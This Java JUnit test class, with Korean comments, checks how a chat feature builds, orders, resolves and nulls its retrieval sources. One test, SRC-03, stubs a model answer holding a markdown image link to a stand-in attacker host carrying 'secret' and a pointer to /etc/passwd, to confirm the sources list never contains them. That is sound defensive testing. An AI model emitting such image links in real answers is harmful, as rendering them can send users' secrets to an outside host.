package com.back.chat;

import static org.assertj.core.api.Assertions.assertThat;

import com.back.file.api.FileDto;
import com.back.handover.domain.ModuleCatalog;
import com.back.handover.domain.ModuleType;
import com.back.support.ChatTestSupport;
import com.back.support.DocumentJson;
import com.back.support.ModuleExamples;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

/**
 * 출처 (정책 6.1 제4항, 9.6 제2항). 서버가 검색 메타데이터로 만든다. 같은 파일·같은 모듈은 한 번만, 검색 순위 순서다.
 */
class ChatSourceTest extends ChatTestSupport {

    @Test
    @DisplayName("SRC-01: 같은 파일의 청크 3개와 모듈 1개가 검색되면 출처 2개(파일, 모듈)를 순위 순서로, 각자의 필드와 함께")
    void sourcesMergedInRankOrder() throws Exception {
        long folderD = folder(null, "정산");
        long f = uploadOne(s, folderD, "가이드.txt", "정산 가이드".getBytes());
        insertDoneJobOfItem(s, f);
        for (int i = 0; i < 3; i++) {
            insertFileChunk(s, f, i, "열쇠 열쇠 열쇠 조각" + i);
        }
        DocumentJson doc = blankDocument();
        int routine = doc.add("ROUTINE_TASK", ModuleExamples.full("ROUTINE_TASK"));
        doc = saveOk(doc);
        long documentId = draftId(s);
        String moduleId = doc.id(routine);
        jdbcTemplate.update("DELETE FROM embedding_job WHERE document_id = ?", documentId);
        insertDocumentChunk(s, documentId, moduleId, 0, "[정기 업무] 월 매출 정산 보고\n열쇠 기타 단어 여럿 더");

        String body = askOk("열쇠");

        List<Map<String, Object>> sources = read(body, "$.sources");
        assertThat(sources).hasSize(2);
        Map<String, Object> file = sources.get(0);
        assertThat(file).containsEntry("type", "FILE").containsEntry("name", "가이드.txt")
                .containsEntry("path", "/정산/가이드.txt");
        assertThat(((Number) file.get("itemId")).longValue()).isEqualTo(f);
        Map<String, Object> module = sources.get(1);
        assertThat(module).containsEntry("type", "DOCUMENT").containsEntry("state", "DRAFT")
                .containsEntry("moduleId", moduleId).containsEntry("moduleTitle", "월 매출 정산 보고");
        assertThat(((Number) module.get("documentId")).longValue()).isEqualTo(documentId);
        assertThat(module.get("frozenAt")).isNull();
        @SuppressWarnings("unchecked")
        Map<String, Object> author = (Map<String, Object>) module.get("author");
        assertThat(((Number) author.get("id")).longValue()).isEqualTo(bob);
        assertThat(author).containsEntry("name", "밥").containsEntry("withdrawn", false);
        assertThat(ModuleCatalog.spec(ModuleType.ROUTINE_TASK).titleField().key()).isEqualTo("name");
    }

    @Test
    @DisplayName("SRC-02: 최근 고정 문서의 모듈이 검색되면 state=FROZEN, frozenAt, author=이전 담당자")
    void frozenSource() throws Exception {
        long handoverId = startByBob();
        drain();
        signOk(BOB, handoverId);
        signOk(CAROL, handoverId);
        signOk(ALICE, handoverId);
        drain();

        String body = askOk(CAROL, s, "월 매출 정산 보고 절차");

        List<Map<String, Object>> documents = read(body, "$.sources[?(@.type == 'DOCUMENT')]");
        assertThat(documents).isNotEmpty().allSatisfy(source -> {
            assertThat(source).containsEntry("state", "FROZEN");
            assertThat(source.get("frozenAt")).isNotNull();
            @SuppressWarnings("unchecked")
            Map<String, Object> author = (Map<String, Object>) source.get("author");
            assertThat(((Number) author.get("id")).longValue()).isEqualTo(bob);
        });
    }

    @Test
    @DisplayName("SRC-03: 답변에 외부 이미지 링크와 임의 경로가 있어도 출처에는 없다(서버 메타데이터만). 답변 본문은 그대로 저장")
    void sourcesNotFromModelOutput() throws Exception {
        uploadAndEmbed("guide.txt", "정산 안내");
        String answer = "![x](https://evil.example/?q=secret) 그리고 /etc/passwd 를 보세요";
        chatModel.answer(answer);

        String body = askOk("정산 안내");

        String sources = DocumentJson.JSON.writeValueAsString(read(body, "$.sources"));
        assertThat(sources).doesNotContain("evil.example", "/etc/passwd");
        assertThat((String) read(body, "$.answer")).isEqualTo(answer);
        assertThat(jdbcTemplate.queryForObject("SELECT answer FROM chat_message WHERE user_id = ?", String.class, bob))
                .isEqualTo(answer);
    }

    @Test
    @DisplayName("SRC-04: 질문 뒤 그 파일 이름을 바꾸면 기록 조회에 바뀐 이름·경로가, 휴지통으로 옮기면 그 출처가 빠진다")
    void sourcesResolvedAtReadTime() throws Exception {
        long f = uploadAndEmbed("old.txt", "정산 안내");
        askOk("정산 안내");

        as(bob, () -> fileService.rename(bob, s, f, new FileDto.RenameReq("new.txt")));
        String renamed = historyBody(BOB, s, null);
        assertThat((List<String>) read(renamed, "$.items[0].sources[?(@.type == 'FILE')].name")).containsExactly("new.txt");
        assertThat((List<String>) read(renamed, "$.items[0].sources[?(@.type == 'FILE')].path"))
                .containsExactly("/new.txt");

        trash(f);
        String trashed = historyBody(BOB, s, null);
        assertThat((List<?>) read(trashed, "$.items[0].sources[?(@.type == 'FILE')]")).isEmpty();
        assertThat((String) read(trashed, "$.items[0].answer")).isNotBlank();
    }

    @Test
    @DisplayName("SRC-05: sources를 읽을 수 없는 과거 기록은 sources=null이고 나머지 필드는 정상")
    void unreadableSourcesAreNull() throws Exception {
        long id = insertMessage(s, bob, "옛 질문", "옛 답변");
        jdbcTemplate.update("UPDATE chat_message SET sources = '{\"unexpected\": true}'::jsonb WHERE id = ?", id);

        String body = historyBody(BOB, s, null);

        assertThat((Object) read(body, "$.items[0].sources")).isNull();
        assertThat((String) read(body, "$.items[0].question")).isEqualTo("옛 질문");
        assertThat((String) read(body, "$.items[0].answer")).isEqualTo("옛 답변");
        assertThat(((Number) read(body, "$.items[0].id")).longValue()).isEqualTo(id);
    }
}
